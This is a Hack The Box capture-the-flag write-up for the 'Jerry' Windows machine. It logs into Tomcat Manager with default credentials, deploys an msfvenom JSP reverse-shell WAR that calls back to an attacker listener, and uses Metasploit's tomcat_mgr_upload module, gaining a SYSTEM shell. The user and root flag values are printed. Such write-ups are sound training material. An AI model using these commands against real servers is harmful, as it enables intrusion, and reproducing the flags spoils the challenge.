---
title: "Jerry - Writeup"
linkTitle: "Jerry"
weight: 18
featured: true
platform: "HTB"
name: "Jerry"
os: "Windows"
difficulty: "Easy"
points: 20
release: "30 Jun 2018"
ip: "10.129.136.9"
# Drop a real avatar at static/img/htb/jerry.png and uncomment:
# avatar: "/img/htb/jerry.png"
tags: ["windows", "tomcat", "default-credentials", "war-deployment", "jsp-reverse-shell", "msfvenom", "metasploit", "system-shell"]
description: "Easy Windows box running Apache Tomcat with its manager console left on default credentials. Deploying a malicious WAR through the Manager App gives a direct SYSTEM shell, no privilege escalation required."
---

{{< htb name="Jerry" os="Windows" difficulty="Easy" points="20" release="30 Jun 2018" ip="10.129.136.9" platform="HTB" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 10.129.136.9
```
```
Open 10.129.136.9:8080
```

Only one port open, 8080, Apache Tomcat's default HTTP port.

![Apache Tomcat 7.0.88 default landing page](/img/htb/jerry/01-tomcat-landing-page.png)

The landing page confirms **Apache Tomcat 7.0.88** and links straight to the Manager App, worth checking before anything else since Tomcat managers are frequently left on default credentials.

## Enumeration

```
Manage App
```

The Manager App prompts for HTTP basic auth.

![Tomcat Manager App login prompt](/img/htb/jerry/02-manager-login-prompt.png)

Tomcat's well-known default credentials, `tomcat:s3cret`, log straight in.

![Tomcat Web Application Manager dashboard after authenticating](/img/htb/jerry/03-manager-dashboard.png)

The Manager App lets any authenticated user deploy a WAR file directly, which Tomcat then unpacks and serves as a running application, a direct path to code execution on the host.

## Initial Foothold

```
(root㉿kali)# msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.15.46 LPORT=4433 -f war -o revshell.war
```
```
Payload size: 1107 bytes
Final size of war file: 1107 bytes
Saved as: revshell.war
```

Upload `revshell.war` through the Manager App's deploy form. Tomcat auto-deploys it at `/revshell`, so hitting that path triggers the JSP payload.

```
(root㉿kali)# rlwrap nc -lnvp 4433
```
```
listening on [any] 4433 ...
connect to [10.10.15.46] from (UNKNOWN) [10.129.136.9] 49192
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\apache-tomcat-7.0.88>whoami /all
whoami /all

USER INFORMATION
----------------

User Name           SID
=================== ========
nt authority\system S-1-5-18
```

Tomcat's service account runs as `nt authority\system`, so the reverse shell lands at the highest privilege level immediately.

## Privilege Escalation

None needed, the shell is already SYSTEM. Both flags sit together on the Administrator desktop.

```
C:\Users\Administrator\Desktop\flags>type "2 for the price of 1.txt"
type "2 for the price of 1.txt"
user.txt
7004dbcef0f854e0fb401875f26ebd00

root.txt
04a8b36e1545a455393d067e772fe90e
```

## Alternative: Metasploit (tomcat_mgr_upload)

Metasploit's dedicated module wraps the same WAR-upload technique end to end.

```
msf > use exploit/multi/http/tomcat_mgr_upload
msf exploit(multi/http/tomcat_mgr_upload) > set rhost 10.129.136.9
msf exploit(multi/http/tomcat_mgr_upload) > set rport 8080
msf exploit(multi/http/tomcat_mgr_upload) > set httpusername tomcat
msf exploit(multi/http/tomcat_mgr_upload) > set httppassword s3cret
msf exploit(multi/http/tomcat_mgr_upload) > set lhost 10.10.15.46
msf exploit(multi/http/tomcat_mgr_upload) > set lport 4411
msf exploit(multi/http/tomcat_mgr_upload) > exploit
```

Same result, a Meterpreter session as SYSTEM, without building or uploading the WAR by hand.

## Lessons learned

- Default credentials are worth testing before anything else once a known admin panel is identified. `tomcat:s3cret` is a documented default, and the Manager App login is the very first thing to try against any exposed Tomcat instance.
- The Tomcat Manager App's WAR deployment feature is code execution by design for anyone who can authenticate to it, there's no separate "exploit" beyond building a payload in the format it expects.
- Tomcat on Windows frequently runs as `nt authority\system` rather than a restricted service account, so a shell through it often skips privilege escalation entirely, confirm the privilege level immediately with `whoami /all` rather than assuming more steps are needed.
- Keep a Metasploit path in mind for common services like Tomcat; `tomcat_mgr_upload` automates the same credential-check-then-deploy flow as a manual WAR upload.
